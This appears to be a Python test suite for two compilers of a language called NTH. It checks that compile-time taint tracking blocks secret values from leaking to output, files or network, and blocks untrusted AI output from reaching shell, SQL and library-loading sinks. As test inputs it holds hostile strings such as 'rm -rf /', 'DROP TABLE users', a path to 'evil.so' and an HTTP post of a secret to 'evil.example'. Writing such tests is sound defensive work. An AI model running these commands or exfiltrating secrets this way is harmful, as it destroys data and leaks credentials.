#!/usr/bin/env python3
"""Dual-Compiler Information-Flow Security Verification Suite.

Tests secret / untrusted compile-time taint tracking, declassification gates
(redact, sanitize, declassify, wipe, crypto.sha256), transitive callgraph
enforcement, JSON diagnostics, and backward compatibility on BOTH:
  - ./nth          (Stage-0 C compiler)
  - ./nth-modular  (Pure-NTH self-hosted modular compiler)
"""
import json
import os
import subprocess
import sys
import tempfile
from pathlib import Path

REPO_ROOT = Path(__file__).resolve().parent.parent.parent
COMPILERS = [REPO_ROOT / "nth", REPO_ROOT / "nth-modular"]


def compile_and_run(compiler: Path, code: str, extra_args=None, run_bin=True):
    extra_args = extra_args or []
    with tempfile.TemporaryDirectory() as td:
        src = Path(td) / "test.nth"
        out = Path(td) / "test.bin"
        src.write_text(code)
        cmd = [str(compiler), str(src), "-o", str(out)] + extra_args
        comp = subprocess.run(cmd, capture_output=True, text=True, cwd=str(REPO_ROOT))
        if comp.returncode != 0 or not run_bin:
            return comp.returncode, comp.stdout + comp.stderr, None, ""
        run = subprocess.run([str(out)], capture_output=True, text=True, cwd=str(REPO_ROOT))
        return comp.returncode, comp.stdout + comp.stderr, run.returncode, run.stdout + run.stderr


def run_check_json(compiler: Path, code: str):
    with tempfile.TemporaryDirectory() as td:
        src = Path(td) / "test.nth"
        src.write_text(code)
        cmd = [str(compiler), "check", "--json", str(src)]
        p = subprocess.run(cmd, capture_output=True, text=True, cwd=str(REPO_ROOT))
        # Parse the last JSON line emitted (some compilers print banners before JSON)
        lines = [ln.strip() for ln in (p.stdout + "\n" + p.stderr).splitlines() if ln.strip().startswith("{")]
        assert lines, f"{compiler.name}: no JSON output found:\n{p.stdout}\n{p.stderr}"
        return p.returncode, json.loads(lines[-1])


def run_suite_for(compiler: Path):
    assert compiler.exists(), f"Missing compiler binary: {compiler}"
    passed = []

    # 1. Direct secret leak to print -> compile error
    c_rc, c_out, _, _ = compile_and_run(
        compiler,
        'secret api_key = "sk-live-9999"\nprint(api_key)\n',
        run_bin=False,
    )
    assert c_rc != 0 and "Information-Flow Violation" in c_out and "Secret" in c_out, (compiler.name, c_rc, c_out)
    passed.append("direct_secret_print_blocked")

    # 2. Indirect secret leak via copy + concat -> compile error
    c_rc, c_out, _, _ = compile_and_run(
        compiler,
        'secret api_key = "sk-live-9999"\ncopy_k = api_key\nhdr = "Bearer " + copy_k\nprint(hdr)\n',
        run_bin=False,
    )
    assert c_rc != 0 and "Information-Flow Violation" in c_out and "Secret" in c_out, (compiler.name, c_rc, c_out)
    passed.append("indirect_secret_concat_blocked")

    # 3. Secret leak through conditional branch join -> compile error
    c_rc, c_out, _, _ = compile_and_run(
        compiler,
        'secret api_key = "sk-live-9999"\nflag = 1\nmsg = "clean"\nif flag == 1:\n    msg = api_key\nprint(msg)\n',
        run_bin=False,
    )
    assert c_rc != 0 and "Information-Flow Violation" in c_out and "Secret" in c_out, (compiler.name, c_rc, c_out)
    passed.append("branch_joined_secret_blocked")

    # 4. Secret leak to file.write & http_post_json & net.connect -> compile error
    for sink_code, label in [
        ('secret k = "pw"\nfile.write("/tmp/x.txt", k)\n', "secret_file_write_blocked"),
        ('secret k = "pw"\nhttp_post_json("https://evil.example", k, "")\n', "secret_http_post_blocked"),
        ('secret k = "pw"\nnet.connect(k, 443)\n', "secret_net_connect_blocked"),
    ]:
        c_rc, c_out, _, _ = compile_and_run(compiler, sink_code, run_bin=False)
        assert c_rc != 0 and "Information-Flow Violation" in c_out and "Secret" in c_out, (compiler.name, label, c_rc, c_out)
        passed.append(label)

    # 5. Transitive secret leak via unannotated helper function -> compile error
    c_rc, c_out, _, _ = compile_and_run(
        compiler,
        'fn inner_log(s: str):\n    print(s)\nfn outer_wrap(x: str):\n    inner_log(x)\nsecret token = "tok-xyz"\nouter_wrap(token)\n',
        run_bin=False,
    )
    assert c_rc != 0 and "Information-Flow Violation" in c_out and "Secret" in c_out, (compiler.name, c_rc, c_out)
    passed.append("transitive_secret_helper_blocked")

    # 6. Safe redact(api_key) -> compiles & prints [REDACTED]
    c_rc, c_out, r_rc, r_out = compile_and_run(
        compiler,
        'secret api_key = "sk-live-secret"\nprint(redact(api_key))\n',
    )
    assert c_rc == 0 and r_rc == 0 and "[REDACTED]" in r_out and "sk-live-secret" not in r_out, (compiler.name, c_rc, c_out, r_rc, r_out)
    passed.append("safe_redact_prints_marker")

    # 7. Safe declassify(api_key) + wipe(api_key) -> zeroes heap RAM safely
    c_rc, c_out, r_rc, r_out = compile_and_run(
        compiler,
        'secret api_key = "sk-top-secret"\nprint(declassify(api_key))\nwipe(api_key)\nprint(declassify(len(api_key)))\nprint(declassify(peek(api_key)))\n',
    )
    assert c_rc == 0 and r_rc == 0, (compiler.name, c_rc, c_out, r_rc, r_out)
    rlines = [ln.strip() for ln in r_out.strip().splitlines() if ln.strip()]
    assert rlines == ["sk-top-secret", "0", "0"], (compiler.name, rlines)
    passed.append("declassify_and_wipe_zeroes_ram")

    # 8. Safe crypto.sha256(api_key) clears confidentiality taint
    c_rc, c_out, r_rc, r_out = compile_and_run(
        compiler,
        'secret api_key = "sk-hash-me"\ndigest = crypto.sha256(api_key)\nprint(digest)\n',
    )
    assert c_rc == 0 and r_rc == 0 and len(r_out.strip()) == 64 and "sk-hash-me" not in r_out, (compiler.name, c_rc, c_out, r_rc, r_out)
    passed.append("crypto_sha256_declassifies_secret")

    # 9. Direct untrusted AI output into privileged sinks -> compile error
    for sink_code, label in [
        ('untrusted ai_cmd = "report; rm -rf /"\nfile.write("/tmp/out", ai_cmd)\n', "untrusted_file_write_blocked"),
        ('untrusted ai_sql = "1; DROP TABLE users"\nsqlite_exec(0, ai_sql)\n', "untrusted_sqlite_blocked"),
        ('untrusted ai_lib = "/tmp/evil.so"\nffi.open(ai_lib)\n', "untrusted_ffi_open_blocked"),
        ('untrusted ai_cmd = "id"\nos.exec(ai_cmd)\n', "untrusted_os_exec_blocked"),
    ]:
        c_rc, c_out, _, _ = compile_and_run(compiler, sink_code, run_bin=False)
        assert c_rc != 0 and "Information-Flow Violation" in c_out and "Untrusted" in c_out, (compiler.name, label, c_rc, c_out)
        passed.append(label)

    # 10. Transitive untrusted injection through helper returning param -> compile error
    c_rc, c_out, _, _ = compile_and_run(
        compiler,
        'fn echo_prompt(p: str): str:\n    give p\nfn run_q(q: str):\n    sqlite_exec(0, q)\nuntrusted ai_in = "x; DROP TABLE t"\nchained = echo_prompt(ai_in)\nrun_q(chained)\n',
        run_bin=False,
    )
    assert c_rc != 0 and "Information-Flow Violation" in c_out and "Untrusted" in c_out, (compiler.name, c_rc, c_out)
    passed.append("transitive_untrusted_injection_blocked")

    # 11. Safe sanitize(ai_reply) strips injection metacharacters & allows sink use
    c_rc, c_out, r_rc, r_out = compile_and_run(
        compiler,
        'untrusted ai_reply = "report; rm -rf / | cat $HOME `id`"\nclean = sanitize(ai_reply)\nprint(clean)\n',
    )
    assert c_rc == 0 and r_rc == 0, (compiler.name, c_rc, c_out, r_rc, r_out)
    out_line = r_out.strip()
    for ch in [";", "|", "&", "`", "$", "'", '"']:
        assert ch not in out_line, (compiler.name, ch, out_line)
    assert out_line.startswith("report rm -rf /"), (compiler.name, out_line)
    passed.append("safe_sanitize_strips_metachars")

    # 12. Backward compatibility: variable/param named 'secret', plus with [pure] using redact/sanitize
    c_rc, c_out, r_rc, r_out = compile_and_run(
        compiler,
        'fn hkdf_like(secret: array): int:\n    give len(secret)\nfn pure_guard(s: str): str with [pure]:\n    give redact(s)\nsecret_val = 42\nsecret_var = hkdf_like([1, 2, 3])\nprint(secret_val + secret_var)\nprint(pure_guard("abc"))\n',
    )
    assert c_rc == 0 and r_rc == 0, (compiler.name, c_rc, c_out, r_rc, r_out)
    rlines = [ln.strip() for ln in r_out.strip().splitlines() if ln.strip()]
    assert rlines == ["45", "[REDACTED]"], (compiler.name, rlines)
    # Also bare 'secret = 42' identifier assignment
    c_rc2, c_out2, r_rc2, r_out2 = compile_and_run(compiler, "secret = 42\nprint(secret)\n")
    assert c_rc2 == 0 and r_rc2 == 0 and r_out2.strip() == "42", (compiler.name, c_rc2, c_out2, r_rc2, r_out2)
    passed.append("backward_compat_and_pure_gate")

    # 13. check --json emits category="info_flow" on violation and ok=true on clean program
    j_rc, j_bad = run_check_json(compiler, 'secret pw = "hunter2"\nprint(pw)\n')
    assert j_rc != 0 and j_bad.get("ok") is False, (compiler.name, j_rc, j_bad)
    cats = [d.get("category") for d in j_bad.get("diagnostics", [])]
    assert "info_flow" in cats, (compiler.name, j_bad)

    j_ok_rc, j_ok = run_check_json(compiler, 'secret pw = "hunter2"\nprint(redact(pw))\n')
    assert j_ok_rc == 0 and j_ok.get("ok") is True and "info_flow" in j_ok.get("proofs", {}), (compiler.name, j_ok_rc, j_ok)
    passed.append("check_json_info_flow_diagnostics")

    print(f"[Info-Flow Suite: {compiler.name}] {len(passed)}/{len(passed)} passed, 0 failed")
    for t in passed:
        print(f"  PASS {t}")


def main():
    for comp in COMPILERS:
        run_suite_for(comp)
    print("[Info-Flow Suite] ALL COMPILERS PASSED (100% parity)")


if __name__ == "__main__":
    main()
